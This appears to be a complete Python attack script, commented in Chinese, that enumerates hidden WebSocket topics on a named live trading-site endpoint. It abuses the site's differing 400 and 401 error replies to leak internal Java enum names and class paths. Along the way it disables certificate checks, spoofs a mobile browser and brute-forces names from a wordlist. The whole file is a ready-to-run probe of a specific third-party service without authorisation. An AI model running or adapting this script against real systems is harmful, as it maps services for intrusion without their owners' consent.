#!/usr/bin/env python3
# ws_topic_enum_oracle.py
# 未授权 WebSocket subscribe Topic 枚举 oracle（枚举校验先于鉴权 → 400 回显内部枚举全名）
# 适用：Spring WebSocket + Java 枚举 Topic 的推送端点；本靶标 wss://app.bitradex.ai/event-contract/ws
# 依赖：pip install websocket-client==1.9.2
import json
import ssl
import sys
import time

import websocket  # websocket-client

URL = "wss://app.bitradex.ai/event-contract/ws"
ORIGIN = "https://app.bitradex.ai"
UA = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) "
      "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1")
DELAY = 3.2  # 秒，别把 oracle 打成 DoS


def probe(payload, timeout=15):
    """发一帧、收一帧，返回 (handshake_headers, response_dict/raw)"""
    ws = websocket.create_connection(
        URL,
        timeout=timeout,
        origin=ORIGIN,
        header=[f"User-Agent: {UA}"],
        sslopt={"cert_reqs": ssl.CERT_NONE},
    )
    try:
        hs = dict(ws.getheaders())
        ws.send(json.dumps(payload, separators=(",", ":")))
        raw = ws.recv()
    finally:
        ws.close()
    try:
        return hs, json.loads(raw)
    except Exception:
        return hs, raw


def subscribe(topic):
    return probe({"method": "subscribe", "params": [topic]})


def classify(resp):
    """400 + No enum constant = 该 topic 不存在（并泄露内部类名）
       401 (token expire/Token expire) = 该 topic 是合法枚举常量，只差鉴权
       200 = 未进鉴权分支/异常路径，按目标实现单独判断"""
    if not isinstance(resp, dict):
        return "OTHER", resp
    code = resp.get("code")
    msg = str(resp.get("msg", ""))
    if code == 400 and "No enum constant" in msg:
        return "NOT_EXIST", msg
    if code == 401:
        return "EXISTS", msg
    return "OTHER", resp


def main():
    # ---- 0) 握手自检：匿名能否 101 ----
    hs, first = subscribe("UNKNOWN_TOPIC_ARTX")
    print("[*] handshake upgrade =", hs.get("upgrade"),
          "| sec-websocket-accept =", bool(hs.get("sec-websocket-accept")))
    print("[*] control frame ->", first)

    verdict, detail = classify(first)
    if verdict != "NOT_EXIST":
        print("[!] oracle 不成立：未知 topic 未返回带枚举全名的 400，停止。")
        # 常见原因：目标改成先鉴权后转换，或边缘直接返回 401/403。
        return 1
    print("[+] oracle 成立，内部类路径 =", detail.split("Topic.", 1)[0] + "Topic")
    time.sleep(DELAY)

    # ---- 1) 小写对照：验证是 Java 枚举常量严格匹配，不是模糊匹配 ----
    hs, r = subscribe("order_open")
    print("[-] lowercase order_open ->", r)
    time.sleep(DELAY)

    # ---- 2) 已知合法常量：应进入鉴权并 401 ----
    hs, r = subscribe("ORDER_OPEN")
    print("[+] ORDER_OPEN ->", r, "|", classify(r)[0])
    time.sleep(DELAY)

    # ---- 3) method 白名单自检（非 subscribe 也放行 = 协议层无校验）----
    hs, r = probe({"method": "zzz"})
    print("[*] method=zzz ->", r)
    time.sleep(DELAY)

    # ---- 4) 字典枚举：一行一个常量名 ----
    if len(sys.argv) < 2:
        print("[*] 未提供字典文件，结束（用法: ws_topic_enum_oracle.py topics.txt）")
        return 0

    with open(sys.argv[1], encoding="utf-8") as f:
        candidates = [ln.strip() for ln in f if ln.strip() and not ln.startswith("#")]

    hits = []
    for i, name in enumerate(candidates, 1):
        hs, r = subscribe(name)
        v, d = classify(r)
        print(f"[{i}/{len(candidates)}] {name} -> {v} {r}")
        if v == "EXISTS":
            hits.append(name)
        time.sleep(DELAY)

    print("\n[=] 合法 topic（需 token 才能订阅）共 %d 个: %s" % (len(hits), ", ".join(hits)))
    return 0


if __name__ == "__main__":
    sys.exit(main())
